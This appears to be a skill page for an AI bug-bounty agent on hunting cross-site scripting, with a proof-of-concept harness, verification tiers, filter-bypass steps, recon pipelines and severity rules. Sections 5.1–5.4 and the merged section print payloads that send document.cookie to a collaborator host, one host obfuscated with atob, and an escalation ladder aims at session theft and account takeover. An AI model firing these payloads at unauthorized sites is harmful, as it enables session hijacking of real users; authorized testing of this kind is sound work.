> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

> Tools: this page names sourcemapper, webcrack, unwebpack, gau, waybackurls, dalfox, playwright, which EVA's sandbox doesn't have; `eva/tool_map` says what to use instead.
> Original text of this page, unchanged: `/workspace/eva-skills/original/xss_hunter_final.md`.

# ZERO FALSE-POSITIVE GATE — single rule that overrides everything

## Dupe Radar — score before you write (0–10; higher = more likely a duplicate)
Run this before the report writer. Add the points; 6+ means very likely a dupe — downgrade or drop.
- +3 same endpoint + bug class already in the program's disclosed / hacktivity reports
- +3 on the program's known-issues, out-of-scope or accepted-risk list, or marked intended in its changelog/docs
- +2 commonly-duped class with no chain: missing security headers, self-XSS, low-impact CORS, SPF/DKIM/DMARC, clickjacking on non-sensitive pages, version banners, rate-limit on non-auth forms
- +2 a public writeup, CVE or blog shows this exact bug on this target
- +1 a scanner (nuclei/dalfox/sqlmap default template) found it and you added nothing
- -2 reached through a new feature, a recent change, a second role, or a mobile/newer API path
- -3 chained into impact nobody has reported
Write the score and the one reason that moved it most into the report notes, then decide.

---

## Fresh surface first — where dupes are thin
First-hour surface (login, homepage, obvious params) is where everyone already reported. Spend time here instead:
- Recently shipped/changed features: changelog, release notes, blog, new routes and feature flags in JS bundles, dated API versions
- Authenticated and multi-role flows: run each action as every role, and one user against another user's object
- Mobile app and `/api/v{n}` variants — older/newer versions often skip a check the web UI enforces
- Business logic: coupons, refunds, credits, quotas, invitations, tier/limit gates
- Then chain: a low finding on fresh surface + one gadget beats a standalone bug everyone has filed

---

## No-hallucination guard
- Never state an endpoint, parameter, CVE or payload you have not seen in this target's own responses, files or traffic. If you inferred it, label it "candidate — unverified" and verify before it reaches a report.
- Every claim ties to a real request/response you can paste. No "could/may/potentially": prove it or kill it.

---

## WAF / CSP / input-filter bypass ladder — to reach and trigger the bug
Authorized testing only: get a *real* payload to the sink, never evade a defender's logging. The harness re-runs tiers 2–4 after each; a bypass counts only if `verdict=PASS` still comes back. Go in order:
1. **Confirm it's the filter.** Send a benign-but-suspicious string (`<x>`, `onxxx=`). 403/challenge = WAF; sanitized-inline = app filter. Pick the ladder that matches.
2. **Tag/attribute variation:** swap `<img onerror>` for `<svg onload>`, `<details ontoggle>`, `<body onpageshow>`; break keywords with `java\tscript:`, `on\x00error`.
3. **Encoding the sink decodes:** HTML-entity, URL/double-URL, unicode escapes in JS-string context, `\u0000`-style in JSON.
4. **CSP route, not just WAF:** JSONP endpoint on an allowed host, a CDN gadget (Angular/Vue on the allow-list), a `nonce` leak, `base-uri`/`object-src` gaps, dangling-markup when script is impossible.
5. **Context swap:** move from HTML-text to attribute, to JS-string, to a hash/postMessage DOM sink the WAF never sees.
6. **Different parser:** mobile view, `/api/v{n}` that renders HTML, a second role's page.
7. **Vendor and parser specifics:** per-WAF notes and body-parser quirks (`Playbooks/waf-bypass.md` Phase 15–16); the full CSP attack order (`Playbooks/csp-bypass.md` Phase 11.9).
**Rule:** bypassed-but-inert = KILL. Cite `waf_bypass_used` / `csp_bypass` from the JSON and paste blocked vs working request.

## Escalation ladder — turn a confirmed XSS into P1/P2
30-minute clock. Prove each rung in the same browser session.
- **Reflected/self-XSS** → find a stored or zero-click delivery, or a cross-user render path → stored / cross-tenant XSS on an authed host (P1).
- **XSS on an authed origin** → steal session/CSRF token → account takeover (P1); or call a state-change API as the victim.
- **XSS on an admin/staff panel** → arbitrary action as admin (P1, CVSS 9.x).
- **DOM XSS via postMessage/prototype-pollution** → only P1/P2 if the full gadget chain fires in one session.
Impact = what the attacker *does to a real user*, with the concrete token/action proved — never "could potentially".

---


## JS recon (essentials — full pipeline in js-recon-agent)
If any web/HTTP target is in scope, before you call recon done:
- Collect JS from all three sources: live DOM + dynamic `<script>`/chunk loads, and passive history (wayback/gau) for dead-but-live and rotated files.
- Recover and read, don't just grep: pull source maps (`.js.map` = full source); deobfuscate webpack/Vite/Next/Nuxt chunks (sourcemapper / webcrack / unwebpack); enumerate lazy chunks from the runtime bootstrap's chunk-id→hash map; grab Service Workers and inline `<script>` from every HTML page.
- Hunt: secrets/tokens (cloud, SaaS, CI/CD, AI keys), hidden/internal/staging endpoints, feature flags, DOM-XSS sinks, postMessage without origin check, client-side auth/role logic, dependency CVEs, historical/version diffs.
- Confirm dynamically before calling anything a finding.
Full mandatory pipeline and tooling: the js-recon-agent skill.


> **Only one thing can become a finding: a payload that, when loaded in the target
> URL in a real headless browser, executes arbitrary JavaScript in the target
> origin, and is captured by `autopoc.py` with `verdict=PASS`.**

Everything else — reflection in HTML, a sink in source, a grep hit, a frame in
DevTools, a hand-typed `alert(1)`, a screenshot from a friend of a friend — is **not
a finding** and never becomes a report. The state machine below kills all of it.

The skill exists to make false positives *impossible by construction*. It does
this by attaching the `autopoc.py` harness to every claim and refusing to
escalate beyond the tier the harness returns.

---

# PART 0 — Discovery first (v2, read this before anything else)

v1 found nothing because it fired one payload shape (`<img … onerror>`) at a
parameter named `xssprobe` and looked for the literal text `alert(1)`. Most real
reflections are in attributes, JS strings and templates where `<` is never needed.
The v2 order is **map → break → prove**:

1. **Map the context** (reflected and stored):
   `python Templates/context_mapper.py --url "https://target/search" --params q,redirect --cookie "s=…"`
   (no `--params` → it reads forms and the query string; `--wordlist` adds common names).
   It prints, per parameter, the context (html-text, attr-dq, js-string-sq, js-template,
   rcdata-textarea, …), which special characters survive raw / escaped / encoded / blocked,
   and the breakout + `--payload-class` to use. Details: `Playbooks/context-breakouts.md`.
2. **Break with the right class**: pass the mapper's class to autopoc with the REAL
   parameter name: `--param q --payload-class attr-dq-event` (or `js-string-sq`,
   `template-literal`, `script-close`, `rcdata-textarea`, `custom --wrap "…{JS}…"`).
3. **DOM**: load `Templates/dom_sink_hooks.js` as an init script (or run
   `taint_tracer.py`), browse with a `zq…` canary in the URL, hash, `window.name` and
   postMessage, and read `window.__sinkHits`. Start from sinks that receive the canary.
   Details: `Playbooks/dom-xss.md` §v2.
4. **Stored**: `context_mapper.py --plant` gives a unique canary + probe to save into a field;
   `--hunt CANARY` crawls the app (other pages, other roles, emails, exports, admin
   views) and maps the context where it renders. Details: `Playbooks/stored-xss.md` §v2.
5. **Framework app?** Look for the escape hatches in `Playbooks/framework-sinks.md`.
6. **Blocked?** Fuzz tags/events allowed by the WAF (`Playbooks/waf-bypass.md` Phase 14–16),
   check sanitizer version for mXSS (`Playbooks/mxss-sanitizer-bypass.md`), and CSP
   (`Playbooks/csp-bypass.md` Phase 10–11).
7. **Prove** with autopoc Tier 1→4 as before. Nothing about the proof bar changed.

---

# PART 1 — The state machine (only path to "finding")

A finding climbs 5 tiers. **At every tier there is exactly one outcome:
PASS or KILL.** No "pending", no "investigate later", no "moved to next round".

```
Tier 0  PASS  payload survives URL/header/POST without normalization-by-server
Tier 1  PASS  payload survives in HTTP response body OR live DOM
Tier 2  PASS  benign marker handler RAN (window.__xss === 1) → DOM sink reached
Tier 3  PASS  document.domain readback == target origin (not attacker/sandbox)
Tier 4  PASS  arbitrary JS payload EVAL/EXEC ran under CSP/WAF observation
   ▲
   └── at ANY tier FAIL or INCONCLUSIVE → KILL (no report, no discussion)
```

If tier 4 PASS is not produced by `autopoc.py`, no report is written.

---

# PART 2 — autopoc.py — the only allow-listed PoC harness

This script is bundled in `Templates/autopoc.py`. It is the **only** way a claim
may be marked "executed in target origin". Every report references its JSON output
and its screenshot filename.

Run signature:

```
python Templates/autopoc.py \
    --url "https://target/page?q=PAYLOAD" \
    --target-origin target.com \
    --payload-class onerror \       # or a context class from context_mapper (PART 0)
    --param q \                     # REAL param name; default 'xssprobe' rarely exists
    --encoding percent \
    --cookies cookies.json \
    --out-dir ./poc
```

It will, in ONE real headless browser session:

1. Probe CSP (header + meta), report permitted script sources.
2. Probe WAF (probe a known-bad string; capture 403/blocked-page fingerprint).
3. Build a Tier-2 marker payload (`<img src=x onerror="window.__xss=1;window.__xss_domain=document.domain">`).
4. Build a Tier-3 readback payload (same onerror, but writes to `data-xssproof`).
5. Build a Tier-4 exec payload — the **payload itself** sets `document.title` to a
   per-run token; the harness only **observes** the title change.
6. Visit the URL up to 6 times (one per payload class + replay).
7. Save screenshot, full-page HTML, HAR, console log, network log, CSP state.
8. Output ONE JSON verdict on stdout.

Output JSON contract:

```json
{
  "verdict": "PASS|KILL|INCONCLUSIVE",
  "tier_reached": 0|1|2|3|4,
  "target_origin": "target.com",
  "executed_origin": "target.com or attacker or empty",
  "csp": {"effective-directives": ["script-src 'self'"], "unsafe-eval": false},
  "waf": {"detected": true, "vendor": "cloudflare", "block_status": 403},
  "evidence": {
    "screenshot": "poc/screenshot.png",
    "html": "poc/page.html",
    "har": "poc/page.har",
    "console": "poc/console.log",
    "network": "poc/network.log"
  },
  "payload_used": "<img src=x onerror=...>",
  "kill_reason": "no reflection / sink never reached / CSP block / sandbox / etc.",
  "ts": "ISO timestamp"
}
```

**Report rule:** report only if `verdict == "PASS"`, `tier_reached == 4`,
`executed_origin == target_origin`, `csp is not None`. If `unsafe_eval == true`,
the report must explain why the bypass is *real*.

---

# PART 3 — Mandatory JS recon before any payload

Tier 0 requires the URL to carry a payload *that the server does not normalize
away before responding*. Tier 1 requires the payload to actually be present in
HTTP or DOM. Both are vacuous without first understanding how the app's
client-side code handles user input.

**Rule:** before running `autopoc.py`, build a taint map of the candidate URL.
The map is at minimum:

```
URL  ?param=…  →  app.js:line  →  sink:?  →  reaches DOM?:Y/N  →  sanitizers:?
```

If any link in this chain is unknown, the tier-1 PASS cannot be claimed even
if the body reflects. Use the JS-recon section (inherited unchanged from the
prior skill, see `References/js-recon.md`) to fill in unknowns.

The state machine REJECTS any finding that cites tier-1 reflection alone.

---

# PART 4 — Anti-autopilot checklist (run before reporting)

A finding will be rejected at submission if ANY of the following are true:

- [ ] **Tier-2 PASS** was not observed in headless browser (not from the harness).
- [ ] **`executed_origin != target_origin`** in the JSON verdict (means exploit ran in attacker iframe / sandbox / popup, not in the target).
- [ ] Payload reflects in an HTML **attribute** that is not an event handler or `href/src/javascript:` scheme **and** context_mapper shows the attribute's quote (or a space, if unquoted) is encoded. *(v2: if the quote survives, it is breakable — run `--payload-class attr-dq-event` / `attr-sq-event` before you kill it.)*
- [ ] Payload is inside `<template>`, a comment, a JSON string, a `<noscript>` block, or a `<script type="text/plain">` block — these are inert.
- [ ] App is React/Vue/Angular and you are citing raw text-node reflection — frameworks auto-escape; raw text reflection is not XSS.
- [ ] DevTools console output of `alert(1)` was achieved by hand-typing, not loaded via the URL.
- [ ] CSP is `script-src 'self'` strict *and* you have no nonce/hash bypass proof AND no `unsafe-eval` route — the payload class is impossible under the deployed CSP.
- [ ] WAF blocks the probe payload and you never tried the bypass → not a finding, a misconfiguration at best.
- [ ] You cite a grep hit from `innerHTML` in jQuery/Sizzle or vendor code without showing the attacker-controlled source path.
- [ ] The screen-shot shows a URL bar pointing at `view-source:` or `data:` instead of `https://target/…`.
- [ ] The same URL loaded WITHOUT the payload produces the same Tier-2 marker result (means the marker isn't reaching a sink — it's pollution from elsewhere). (N-08 fix: this is now an executable control — see `VERIFICATION.md` §Negative control; a junk alphanumeric value must give `verdict == "KILL"`.)

Any unchecked box → KILL.

---

# PART 5 — Multiple paths to "real XSS"

Even when a real XSS exists, it usually lives behind one of these
non-trivial primitives. Pick the right one for the class.

## 5.1 — Reflected, parameter-driven
```
Tier 2: ?q=<img src=x onerror="window.__xss=1">
         → real browser, real handler ran, window.__xss === 1
Tier 4:  ?q=<img src=x onerror="document.title='XSSP_<token>';fetch('//collab/<token>/'+btoa(document.cookie))">
         → collab receives the request with per-run nonce → PASS
```

## 5.2 — Reflected, JSON-string context
```
Response: {"q": "<PAYLOAD>"}
Tier 2:  ?q=</script><img src=x onerror="window.__xss=1">
Tier 4:  ?q=</script><img src=x onerror="fetch('/anything?'+document.cookie)">
```
A second-order eval (a script tag later reads the JSON) is required; if absent, kill.

## 5.3 — DOM, hash-based router
```
Tier 2:  /page#<img src=x onerror="window.__xss=1">
Tier 4:  /page#<img src=x onerror="fetch('//collab/?c='+document.cookie)">
```
The router must render the hash into HTML *after* the page is loaded. If
rendering is escaped or sanitized, kill.

## 5.4 — postMessage-based DOM
```
Parent frame posts: {action:"render", html: payload}
Tier 2 payload: window.addEventListener('message', e => { document.body.innerHTML = e.data.html })
Tier 4: same with eval/exfiltration.
```
Hunting: use `--payload-class postmessage` with `autopoc.py`. The harness
navigates to the target URL, then uses `window.postMessage()` to deliver the
payload — testing for missing origin validation in message event listeners.

```
python Templates/autopoc.py \
    --url "https://target/page-with-listener" \
    --target-origin target.com \
    --payload-class postmessage \
    --out-dir ./poc
```

> **Note (O-07 fix):** The `postmessage` payload class is now auto-deliverable.
> The harness posts the payload via `window.postMessage(payload, '*')` after
> page load, simulating an attacker frame posting to the target window.

## 5.5 — File upload + extension
- SVG with embedded `<script>` — only XSS if the SVG is served from the
  target origin and rendered inline (not downloaded).

## 5.6 — JS-string template literal
- Backticks rendering of attacker data into `document.title`/`innerHTML`.

## 5.7 — DOM Clobbering 2.0 + prototype-pollution gadgets
- Triggers only with chained gadget — usually the chain is brittle; do not
  claim unless all gadgets verified in same browser session.

## 5.8 — Stored
- The only difference is the storage path. **Tier 2 must still run in the
  browser session that loaded the page that a *victim* would load.** A
  screenshot from your own session is not sufficient if the storage triggers
  in someone else's view.

## 5.9 — Blind
- Use `autopoc.py --blind-collab https://your-collab.example.com`. The collab URL
  is interpolated **into the payload itself** with a per-run nonce, so the
  callback can only come from the payload executing (not the harness).
  Run a local listener if you don't have a hosted collab:
  ```
  python -m http.server 8080   # or use interactsh-client
  autopoc.py --blind-collab http://YOUR_IP:8080 ...
  ```

---

# PART 6 — Severity rubric (only after PASS at tier 4)

```
Tier 4 PASS  →  decide severity by IMPACT CLASS:

P1 (CVSS 9.x):  Stored XSS → staff / admin panel → arbitrary code as the admin
P1 (CVSS 8.x):  Reflected/DOM XSS → pre-auth, on a portal/auth host
P1 (CVSS 8.x):  Stored XSS → cross-tenant → other users execute arbitrary code
P2 (CVSS 7.x):  Reflected/DOM XSS → user click on attacker link → arbitrary code
P2 (CVSS 7.x):  Blind XSS → admin panel
P3 (CVSS 5.x):  Self-XSS (without chain) → informational
P4 (CVSS 3.x):  CSP *report only* (no XSS confirmed) → config issue
```

If tier 4 PASS'd but impact is Self-XSS-without-chain, it is **NOT P2** —
it is P3 (or N/A in kill-list §1). Do not inflate.

---

# PART 7 — When the model thinks it has an XSS, the harness judges it

> The model's claim ("I see <img> in the response body, this is XSS") is **not
> authoritative**. `autopoc.py`'s JSON verdict is authoritative. The submitter
> pastes the JSON output into the report; nothing else is accepted.

Disagreement between the model's intuition and the harness:
- Harness says KILL, model says PASS → KILL wins. Always.
- Model says KILL, harness says PASS → still need a human re-run before submit.

---

# PART 8 — Operational rules for this skill

- **Speed:** Tier 4 PASS with one screenshot + one HAR + one recorded
  `page.url` assertion is enough; do not run beyond what is needed.
  (Headless mode cannot produce a URL bar screenshot — use `page.url` instead.)
- **No automation-only findings:** if a scanner (Dalfox/XSStrike) flags a
  reflection, run autopoc on it — scanner output is treated as **input to
  tier 0**, not as an XSS.
- **`window.__xss=1` requirement:** every payload tested with `--payload-class onerror`
  must set `window.__xss=1` in its handler. This is the Tier-2 gate. If you write
  custom payloads for the playbooks, include this marker or they will fail Tier 2.
- **Three strikes per URL:** if Tier 2 fails three times, KILL. Move on.
- **CSP bypass:** see `Playbooks/csp-bypass.md`. Re-run tier 2-4 after
  every bypass attempt — bypassed-but-inert payloads are still KILL.
- **WAF bypass:** see `Playbooks/waf-bypass.md`. Re-run tier 2-4.
- **Bypass escalation is now built into `autopoc.py`.** When a tier's default
  payload is blocked, the harness escalates through the mutation engine
  (`generate_waf_payload_mutations`) and, for tier 2, the CSP bypass engine
  (JSONP probe, CDN gadgets, nonce leak). Escalation is payload-side only: the
  mutation is delivered through `--param` and must survive reflection, so a
  PASS still means the target reflected and ran the JS.
- **Escalation knobs:** `--waf-bypass auto|aggressive|off` (default `auto` =
  escalate when the WAF probe detects a block) and `--csp-bypass auto|aggressive|off`
  (default `auto`). Use `off` to time-box a run against a slow/hostile target —
  escalation is ~50 navigations per tier, roughly a minute each.
- **New evidence fields to cite:** `waf_bypass_used` (name of the mutation that
  passed), `evidence.waf_bypass_payload_t2/t3/t4` (the payload that worked),
  `csp_bypass` (the CSP weakness the payload exploited), and
  `csp_bypass_evidence` / `csp_bypass_attempted` (surfaced on a KILL so a
  negative result still shows what was tried). `waf_bypass_required` is set on
  PASS when the WAF probe was blocked.
- **No "we'll find the chain later"** — chain components must be present
  in the same browser session before submitting.

---

# PART 9 — Auto-discovery hooks (optional but powerful)

Use only as the *first* pass to generate candidate URLs:

```powershell
# Find every URL with a query parameter across the target's live host (requires katana/waybackurls in PATH)
waybackurls "$TARGET" | Select-String -Pattern "\?[^=]+=" | Sort-Object -Unique > "$TARGET.reflections.txt"
# OR
gau "$TARGET" --subs | Select-String -Pattern "\?[^=]+=" | Sort-Object -Unique > "$TARGET.reflections.txt"
# OR crawl with katana
katana -u "https://$TARGET" -jc -d 5 -silent | Select-String -Pattern "\?[^=]+=" | Sort-Object -Unique > "$TARGET.reflections.txt"
```

Then batch through autopoc.py:

```python
import json, subprocess, sys
results = []
for url in open(sys.argv[1]):
    url = url.strip()
    # N-04 fix: use subprocess.run (not check_output) so KILL (exit 1) doesn't crash the loop
    result = subprocess.run(
        ["python", "Templates/autopoc.py", "--url", url, "--target-origin", sys.argv[2]],
        capture_output=True, text=True
    )
    if not result.stdout:
        continue
    try:
        j = json.loads(result.stdout)
    except json.JSONDecodeError:
        continue
    if j.get("verdict") == "PASS" and j.get("tier_reached") == 4:
        print(f"[!!] {url} → {j}")
        results.append(url)

print(f"\n{len(results)} confirmed XSS across {sum(1 for _ in open(sys.argv[1]))} URLs")
```

**Output of this script is a real finding-list.** Empty output = no XSS = no report.

---

# PART 10 — Templates index

- `Templates/context_mapper.py` — v2 discovery: context + char survival + suggested class; `--plant` / `--hunt` for stored (see PART 0).
- `Templates/dom_sink_hooks.js` — v2 init script that records sink writes carrying the canary (`window.__sinkHits`).
- `Templates/taint_tracer.py` — Playwright source→sink tracer for DOM XSS.
- `Templates/autopoc.py` — the *only* allow-listed PoC harness (see PART 2); v2 adds context classes and `--wrap`.
- `Templates/cookies_template.py` — convert Cookie-Editor JSON to Playwright.
- `Templates/probe_xss.py` — lightweight recon probe; calls the harness for final verdict.
- `Templates/enum_xss.py` — DEPRECATED. Use `autopoc.py` directly per URL.

---

# PART 11 — Playbooks index (inherited)

- `Playbooks/dom-xss.md`, `reflected-xss.md`, `stored-xss.md`, `blind-xss.md`
- `Playbooks/context-breakouts.md` — v2: context → breakout → autopoc class table
- `Playbooks/mxss-sanitizer-bypass.md` — v2: DOMPurify/sanitizer versions, mXSS, sanitizer settings, markdown pipelines
- `Playbooks/framework-sinks.md` — v2.1: React/Next, Vue, Angular/AngularJS, Svelte, Lit, Ember, jQuery escape hatches
- `Playbooks/waf-bypass.md` (Phase 14: method first; Phase 15: per-vendor notes for 14 WAFs; Phase 16: body-parser differentials), `csp-bypass.md` (Phase 10: 2025–26 checklist; Phase 11: nonce leak + cache reuse, static nonces, dangling markup, header-less paths, unsafe-hashes, CDN allow-lists, Trusted Types gaps)
- `Playbooks/windows-vectors.md`

---

# PART 12 — References (inherited)

- `References/payload-arsenal.md`
- `References/source-sink-matrix.md`
- `References/disclosed-report-patterns.md`
- `References/js-recon.md`

---

# Starting protocol

The skill begins with **the harness first**. When activated, the model is to
produce, in this order:

1. **`autopoc.py --help`** to confirm the harness is callable.
2. **One run** against a guaranteed-inert target (e.g. `https://example.com/`)
   to confirm Tier-0/1 doesn't false-positive.
3. **`context_mapper.py`** on each candidate URL/parameter (PART 0); DOM pages get
   `dom_sink_hooks.js`; stored inputs get `--plant` then `--hunt`.
4. **Per-URL eval** against any candidate URL, with the real `--param` and the
   mapper's `--payload-class`.
5. **Severity** only after `verdict=PASS`.

If steps 1-2 don't both succeed, the user is told "harness unavailable,
hunting paused" — *no tier escalation without the harness*.

## Merged from xss_hunter

The parts of the old page xss_hunter that were not already here.

```
python Templates/autopoc.py \
    --url "https://target/page?q=PAYLOAD" \
    --target-origin target.com \
    --payload-class onerror/event/attr/js \
    --cookies cookies.json \
    --out-dir ./poc
```

1. Probe CSP (header + meta), report permitted script sources.
2. Probe WAF (probe a known-bad string; capture 403/blocked-page fingerprint).
3. Build a Tier-2 marker payload (`<img src=x onerror="window.__xss=1;window.__xss_domain=document.domain">`).
4. Build a Tier-3 readback payload (same onerror, but writes to `data-xssproof`).
5. Build a Tier-4 exec payload (`<img src=x onerror="fetch('//'+atob('Y29sbGF...').slice(2)+'/?c='+document.cookie)">` or `;eval(...)`).
6. Visit the URL up to 6 times (one per payload class + replay).
7. Save screenshot, full-page HTML, HAR, console log, network log, CSP state.
8. Output ONE JSON verdict on stdout.

**Report rule:** report only if `verdict == "PASS"`, `tier_reached == 4`,
`executed_origin == target_origin`, `unsafe-eval != true` (without explaining
why the bypass is *real*).

- [ ] **Tier-2 PASS** was not observed in headless browser (not from the harness).
- [ ] **`executed_origin != target_origin`** in the JSON verdict (means exploit ran in attacker iframe / sandbox / popup, not in the target).
- [ ] Payload reflects in an HTML **attribute** but the attribute is *not* an event handler or `href/src/javascript:` scheme — attribute-context reflection without sink proof is **not XSS**.
- [ ] Payload is inside `<template>`, a comment, a JSON string, a `<noscript>` block, or a `<script type="text/plain">` block — these are inert.
- [ ] App is React/Vue/Angular and you are citing raw text-node reflection — frameworks auto-escape; raw text reflection is not XSS.
- [ ] DevTools console output of `alert(1)` was achieved by hand-typing, not loaded via the URL.
- [ ] CSP is `script-src 'self'` strict *and* you have no nonce/hash bypass proof AND no `unsafe-eval` route — the payload class is impossible under the deployed CSP.
- [ ] WAF blocks the probe payload and you never tried the bypass → not a finding, a misconfiguration at best.
- [ ] You cite a grep hit from `innerHTML` in jQuery/Sizzle or vendor code without showing the attacker-controlled source path.
- [ ] The screen-shot shows a URL bar pointing at `view-source:` or `data:` instead of `https://target/…`.
- [ ] The same URL loaded WITHOUT the payload produces the same Tier-2 marker result (means the marker isn't reaching a sink — it's pollution from elsewhere).

## 5.1 — Reflected, parameter-driven
```
Tier 2: ?q=<img src=x onerror="window.__xss=1">
         → real browser, real handler ran, window.__xss === 1
Tier 4:  ?q=<img src=x onerror="(new Image).src='//collab/?c='+document.cookie">
         → collab receives the request → PASS
```

## 5.4 — postMessage-based DOM
```
Parent frame posts: {action:"render", html: payload}
Tier 2 payload: window.addEventListener('message', e => { document.body.innerHTML = e.data.html })
Tier 4: same with eval/exfiltration.
```
Hunting: `autopoc.py --post-message '{"action":"render","html":"<img src=x onerror=..."}'`

## 5.9 — Blind
- Use `autopoc.py --blind-collab https://your.xss.ht`. Required because you
  cannot drive a victim session.

- **Speed:** Tier 4 PASS with one screenshot + one HAR + one screenshot of
  the URL bar is enough; do not run beyond what is needed.
- **No automation-only findings:** if a scanner (Dalfox/XSStrike) flags a
  reflection, run autopoc on it — scanner output is treated as **input to
  tier 0**, not as an XSS.
- **Three strikes per URL:** if Tier 2 fails three times, KILL. Move on.
- **CSP bypass:** see `Playbooks/csp-bypass.md`. Re-run tier 2-4 after
  every bypass attempt — bypassed-but-inert payloads are still KILL.
- **WAF bypass:** see `Playbooks/waf-bypass.md`. Re-run tier 2-4.
- **No "we'll find the chain later"** — chain components must be present
  in the same browser session before submitting.

```bash
# Find every URL with a query parameter across the target's live host
echo "$TARGET" | waybackurls | grep -E '\?[^=]+=' | sort -u > $TARGET.reflections.txt
# OR
echo "$TARGET" | gau --subs | grep -E '\?[^=]+=' | sort -u > $TARGET.reflections.txt
# OR crawl with katana
katana -u "https://$TARGET" -jc -d 5 -silent | grep -E '\?[^=]+=' | sort -u > $TARGET.reflections.txt
```

```python
import json, subprocess, sys
results = []
for url in open(sys.argv[1]):
    url = url.strip()
    j = json.loads(subprocess.check_output(
        ["python", "Templates/autopoc.py", "--url", url, "--target-origin", sys.argv[2]],
        stderr=subprocess.DEVNULL))
    if j["verdict"] == "PASS" and j["tier_reached"] == 4:
        print(f"[!!] {url} → {j}")
        results.append(url)

print(f"\n{len(results)} confirmed XSS across {sum(1 for _ in open(sys.argv[1]))} URLs")
```

- `Templates/autopoc.py` — the *only* allow-listed PoC harness (see PART 2).
- `Templates/cookies_template.py` — convert Cookie-Editor JSON to Playwright.
- `Templates/enum_xss.py` — DEPRECATED. Use `autopoc.py` directly per URL.

- `Playbooks/dom-xss.md`, `reflected-xss.md`, `stored-xss.md`, `blind-xss.md`
- `Playbooks/waf-bypass.md`, `csp-bypass.md`
- `Playbooks/windows-vectors.md`

1. **`autopoc.py --help`** to confirm the harness is callable.
2. **One run** against a guaranteed-inert target (e.g. `https://example.com/`)
   to confirm Tier-0/1 doesn't false-positive.
3. **Per-URL eval** against any candidate URL.
4. **Severity** only after `verdict=PASS`.

<!-- 2026-11 cross-cutting lessons (appended by a mobile-CIAM programme session) -->

## TIER-0 GATE — raw storage is NOT execution (added 2026-11-17)

A payload echoed **raw** in a JSON/API response is **not** a finding. Plenty of platforms store
user input raw and escape it at render time (Rails `h()`, React text nodes, DOMPurify at the
component). Prove the whole chain before you write anything down as a finding:

1. **Find the sink.** Grep the theme/app JS for the API field name, find where it becomes DOM
   (`innerHTML`, `dangerouslySetInnerHTML`, jQuery `$(`...`)`). Note whether a sanitizer wraps it.
   A dirty sink is only a *candidate*.
2. **Prove the sink executes.** Call the sink directly in the page context with your payload
   (e.g. `buildHtml('<img src=x onerror=window.__xss=1>')`) and confirm the flag/dialog fires.
   Still only a candidate: the sink may receive pre-escaped data.
3. **Prove the data path is unescaped.** Fetch the *exact* response the victim page consumes
   (same endpoint, same params, same session type) and look for the RAW payload
   (`<img`, not `&lt;img`). If the API/serializer/template escapes anywhere in the path, the sink
   receives entities, renders text, and the vector is **dead**.
4. **Prove cross-user reachability.** The payload must fire on a page a *different* user can
   reach, or in a context that crosses a security boundary (storefront -> merchant admin,
   victim -> attacker). Self-XSS is explicitly out of scope in most programs.

**KILL rule:** escaping *anywhere* in the data path kills it, no matter how dirty the sink looks.
Only a sink+data-path proof counts as evidence.

**Field-level lesson:** customer-controlled values often include more than the obvious ones —
cart line-item **option/addon values**, address book fields, checkout "additional information",
customer note fields, and product-option free text. Enumerate them by posting a unique payload
into each input and diffing what comes back out of the API.

## 2026-11-21 — Angular: read the sanitizer before you claim the innerHTML sink

### L-ANGULAR-SANITIZER — an `[innerHTML]` binding is NOT a finding by itself

Angular's DOM sanitizer runs on `[innerHTML]` bindings **unless** the bound value is a
`SafeHtml`. To decide a DOM-XSS claim in an Angular app, read TWO things in the compiled
bundle:

1. the compiled template instruction -- look for `ɵɵsanitizeHtml` on the `innerHTML`
   property binding. If it is there, the value is sanitised at render time;
2. the pipe in the binding chain -- `this.sanitizer.sanitize(SecurityContext.HTML, e)`
   returns a **plain string**, so the sanitizer runs a second time and the payload is
   stripped. Only a pipe that returns `bypassSecurityTrustHtml(...)` escapes it.

If both are present, the sink is closed: `<img src=x onerror=...>` loses its handler and
`<script>` is removed. Angular 18.x's sanitizer also closes the known mXSS shapes
(`math`/`mtext`/`mglyph`/`style` and SVG variants), so do not reach for those on a current
Angular.

### L-OPTION-INJECTION-SURFACE — where to look for a DOM sink in an SPA

Apps that merge **URL query parameters into their option set** create a link-shareable
sink: any option the template renders is attacker-controlled. The triage is:

1. find the option merge and read its **denylist** -- a short denylist (e.g. the branding
   keys) means every other option is settable by a link, including nested objects if the
   query value is JSON (`?banner={"enabled":true,"content":"..."}`);
2. list the options the template renders (`innerHTML`, `[href]`, `bypassSecurityTrust*`);
3. for each one, decide: sanitised (closed), a URL context (Angular strips
   `javascript:`), or a text interpolation (inert);
4. only then write a payload.

Note that a CSP meta with `script-src 'self' ... 'unsafe-inline' 'unsafe-eval'` does NOT
make an Angular `innerHTML` exploitable -- the sanitizer runs before the browser does, so
the policy never sees the handler. Conversely, a permissive CSP does make a *non*-Angular
sink (a raw `v-html` on a Vue app, a `dangerouslySetInnerHTML` on React) worth the
effort.

<!-- 2026-12 P1-PHASE PART-2 LESSONS -->